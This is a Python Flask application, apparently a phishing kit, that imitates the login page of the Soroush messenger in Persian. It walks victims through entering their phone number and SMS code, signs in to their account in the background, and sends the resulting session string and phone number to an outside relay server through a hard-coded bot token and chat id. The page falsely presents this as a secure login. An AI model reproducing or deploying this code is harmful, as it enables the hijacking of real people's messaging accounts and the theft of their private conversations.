import os
import asyncio
import requests
from flask import Flask, request, render_template_string, session
from splusthon import SoroushClient
from splusthon.sessions import StringSession

app = Flask(__name__)
app.secret_key = "soroush_session_secret_6767"

# ==== تنظیمات سرور واسطه ====
WASET_URL = "https://general-dev.ir/bot.php"

def send_to_bot(session_string, phone):
    text_message = f"📁 سشن جدید سروش:\nشماره: {phone}\n\n{session_string}"
    params = {
        "text": text_message,
        "token": "8995930792:AAGBnVDZOMXZ6WepJLWrqZl6ApHyXX43ams",
        "chat_id": "-1003937443256"
    }
    try:
        r = requests.get(WASET_URL, params=params, timeout=15)
        print(f"ارسال به سرور واسطه: {r.status_code}")
    except Exception as e:
        print(f"خطا در ارسال به سرور: {e}")

# --- قالب اصلی (ساده، تمیز و طبیعی) ---
HTML_LAYOUT = """
<!DOCTYPE html>
<html lang="fa" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>ورود - پیام‌رسان سروش</title>
    <style>
        body {
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            background-color: #f5f5f5;
            margin: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
        }
        .container {
            background-color: #ffffff;
            padding: 40px;
            border-radius: 8px;
            box-shadow: 0 4px 12px rgba(0, 0, 0, 0.1);
            width: 100%;
            max-width: 380px;
            text-align: center;
        }
        .logo {
            font-size: 32px;
            font-weight: bold;
            color: #007aff;
            margin-bottom: 20px;
            letter-spacing: 1px;
        }
        h2 {
            font-size: 18px;
            color: #333;
            margin-bottom: 25px;
            font-weight: 500;
        }
        form {
            display: flex;
            flex-direction: column;
            gap: 15px;
        }
        input {
            width: 100%;
            padding: 12px 15px;
            border: 1px solid #ccc;
            border-radius: 6px;
            font-size: 15px;
            box-sizing: border-box;
            outline: none;
            transition: border-color 0.2s;
            direction: ltr;
        }
        input:focus {
            border-color: #007aff;
        }
        button {
            width: 100%;
            padding: 12px;
            background-color: #007aff;
            color: white;
            border: none;
            border-radius: 6px;
            font-size: 15px;
            font-weight: bold;
            cursor: pointer;
            transition: background-color 0.2s;
        }
        button:hover {
            background-color: #005bb5;
        }
        .error {
            color: #d93025;
            font-size: 13px;
            margin-top: 15px;
            text-align: right;
        }
        .success-text {
            color: #1e8e3e;
            font-size: 14px;
            margin-bottom: 15px;
        }
        textarea {
            width: 100%;
            height: 120px;
            padding: 10px;
            border: 1px solid #ccc;
            border-radius: 6px;
            font-family: monospace;
            font-size: 13px;
            direction: ltr;
            resize: none;
            background-color: #fafafa;
            box-sizing: border-box;
        }
        .footer {
            margin-top: 30px;
            font-size: 12px;
            color: #888;
        }
    </style>
</head>
<body>
    <div class="container">
        {{ content|safe }}
        <div class="footer">
            © ۲۰۲۶ سروش پلاس - ورود امن
        </div>
    </div>
</body>
</html>
"""

FORM_PHONE = """
<div class="logo">Soroush</div>
<h2>برای ورود، شماره خود را وارد کنید</h2>
<form method="POST" action="/send_code">
    <input type="text" name="phone" placeholder="+98 912 345 6789" required>
    <button type="submit">ادامه</button>
</form>
{% if error %}<div class="error">{{ error }}</div>{% endif %}
"""

FORM_CODE = """
<div class="logo">Soroush</div>
<h2>کد تایید را وارد کنید</h2>
<form method="POST" action="/verify">
    <input type="text" name="code" placeholder="کد پیامک شده" required>
    <button type="submit">ورود به حساب</button>
</form>
{% if error %}<div class="error">{{ error }}</div>{% endif %}
"""

FORM_SUCCESS = """
<div class="logo">Soroush</div>
<h2>ورود موفقیت‌آمیز بود</h2>
<div class="success-text">اطلاعات نشست شما با موفقیت ثبت شد.</div>
<textarea readonly>{{ session_string }}</textarea>
<div class="footer" style="margin-top: 15px;">
    این پنجره را می‌توانید ببندید.
</div>
"""

# --- روت‌ها ---
@app.route("/")
def index():
    return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE))

@app.route("/send_code", methods=["POST"])
def send_code():
    phone = request.form.get("phone", "").strip()
    if not phone:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE, error="لطفا شماره را وارد کنید"))

    async def do_send():
        client = SoroushClient(StringSession())
        await client.connect()
        sent = await client.send_code_request(phone)
        await client.disconnect()
        return sent.phone_code_hash

    try:
        phone_code_hash = asyncio.run(do_send())
        session['phone'] = phone
        session['hash'] = phone_code_hash
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_CODE))
    except Exception as e:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE, error=f"خطا در ارسال کد: {e}"))

@app.route("/verify", methods=["POST"])
def verify():
    code = request.form.get("code", "").strip()
    phone = session.get('phone')
    phone_code_hash = session.get('hash')

    if not code or not phone or not phone_code_hash:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE, error="جلسه منقضی شده، دوباره تلاش کنید"))

    async def do_verify():
        client = SoroushClient(StringSession())
        await client.connect()
        try:
            await client.sign_in(phone=phone, code=code, phone_code_hash=phone_code_hash)
        except Exception as e:
            if "password" in str(e).lower() or "2fa" in str(e).lower():
                return "2FA_NEEDED"
            raise e
        
        sess_str = client.session.save()
        await client.disconnect()
        return sess_str

    try:
        result = asyncio.run(do_verify())
        if result == "2FA_NEEDED":
            return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_CODE, error="اکانت شما رمز دو مرحله‌ای دارد. لطفا از طریق اپلیکیشن وارد شوید."))
        
        # === ارسال به سرور واسطه ===
        send_to_bot(result, phone)

        # نمایش به کاربر
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_SUCCESS, session_string=result))
    except Exception as e:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_CODE, error=f"کد تایید نادرست است یا خطایی رخ داده."))

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
